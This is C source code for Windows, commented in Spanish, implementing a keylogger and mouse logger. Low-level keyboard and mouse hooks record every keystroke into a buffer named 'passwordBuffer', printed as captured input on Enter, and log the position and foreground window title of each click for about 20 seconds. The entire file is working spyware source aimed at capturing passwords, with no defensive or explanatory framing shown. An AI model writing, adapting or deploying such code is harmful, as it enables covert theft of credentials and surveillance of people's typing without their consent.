#include <Windows.h>
#include <stdio.h>

#define MONITOR_TIME 20000

HHOOK g_KeyLogger = NULL;
HHOOK g_MouseLogger = NULL;


WCHAR passwordBuffer[256] = { 0 };
int bufferIndex = 0;

LRESULT MouseCallBack(int nCode, WPARAM wParam, LPARAM lParam) {

	MSLLHOOKSTRUCT* mouseData = (MSLLHOOKSTRUCT*)lParam;

	if (wParam == WM_LBUTTONDOWN) {
		POINT pt = mouseData->pt;

		// Obtener la ventana en primer plano
		HWND hWnd = GetForegroundWindow();

		CHAR windowTitle[256] = { 0 };
		GetWindowTextA(hWnd, windowTitle, sizeof(windowTitle));

		printf("Click en X: %d Y: %d - Ventana: %s\n", pt.x, pt.y, windowTitle);
	}

	if (wParam == WM_RBUTTONDOWN) {
		POINT pt = mouseData->pt;

		// Obtener la ventana en primer plano
		HWND hWnd = GetForegroundWindow();

		CHAR windowTitle[256] = { 0 };
		GetWindowTextA(hWnd, windowTitle, sizeof(windowTitle));

		printf("Click en X: %d Y: %d - Ventana: %s\n", pt.x, pt.y, windowTitle);
	}

	if (wParam == WM_MBUTTONDOWN) {
		POINT pt = mouseData->pt;

		// Obtener la ventana en primer plano
		HWND hWnd = GetForegroundWindow();

		CHAR windowTitle[256] = { 0 };
		GetWindowTextA(hWnd, windowTitle, sizeof(windowTitle));

		printf("Click en X: %d Y: %d - Ventana: %s\n", pt.x, pt.y, windowTitle);
	}

	return CallNextHookEx(NULL, nCode, wParam, lParam);
}



LRESULT HookCallBack(int nCode, WPARAM wParam, LPARAM lParam) {

	KBDLLHOOKSTRUCT* keyData = (KBDLLHOOKSTRUCT*)lParam;

	if (nCode == HC_ACTION && wParam == WM_KEYDOWN) {
		if (keyData->vkCode == VK_RETURN) {
			printf("Input capturado: %ls \n", passwordBuffer);
			memset(passwordBuffer, 0, sizeof(passwordBuffer));
			bufferIndex = 0;
		}

		else if (keyData->vkCode == VK_BACK && bufferIndex > 0) {
			bufferIndex--;
			passwordBuffer[bufferIndex] = L'\0';
		}

		else if (keyData->vkCode == VK_SHIFT ||
			keyData->vkCode == VK_LSHIFT ||
			keyData->vkCode == VK_RSHIFT ||
			keyData->vkCode == VK_CONTROL ||
			keyData->vkCode == VK_MENU) {
			// ignorar teclas
		}
		
		else {

			BYTE keyState[256] = { 0 };
			GetKeyboardState(keyState);

			// Detectar Shift
			if (GetAsyncKeyState(VK_SHIFT) & 0x8000)
				keyState[VK_SHIFT] = 0x80;

			keyState[VK_CAPITAL] = (BYTE)(GetKeyState(VK_CAPITAL) & 0x01);

			WCHAR buffer[2] = { 0 };
			ToUnicode(keyData->vkCode, keyData->scanCode, keyState, buffer, 2, 0);
			if (buffer[0] != 0)
				passwordBuffer[bufferIndex++] = buffer[0];
		}

	}


	return CallNextHookEx(NULL, nCode, wParam, lParam);
}


BOOL KeyLogger() {

	MSG Msg = { 0 };

	g_KeyLogger = SetWindowsHookExW(
		WH_KEYBOARD_LL,
		(HOOKPROC)HookCallBack,
		NULL,
		NULL
	);

	g_MouseLogger = SetWindowsHookExW(WH_MOUSE_LL,(HOOKPROC)MouseCallBack, NULL, NULL);


	if (!g_KeyLogger) {
		printf("Failed SetWindowsHookW: %d \n", GetLastError());
		return FALSE;
	}

	while (GetMessageW(&Msg, NULL, NULL, NULL)) {
		DefWindowProcW(Msg.hwnd, Msg.message, Msg.wParam, Msg.lParam);
	}

	return TRUE; 
}


int main() {

	HANDLE hThread = CreateThread(NULL, NULL, (LPTHREAD_START_ROUTINE)KeyLogger, NULL, NULL, NULL);
	if (hThread)
		WaitForSingleObject(hThread, MONITOR_TIME);

	if (g_KeyLogger && !UnhookWindowsHookEx(g_KeyLogger)) {
		printf("Finish");
	}
	
	return 0;
}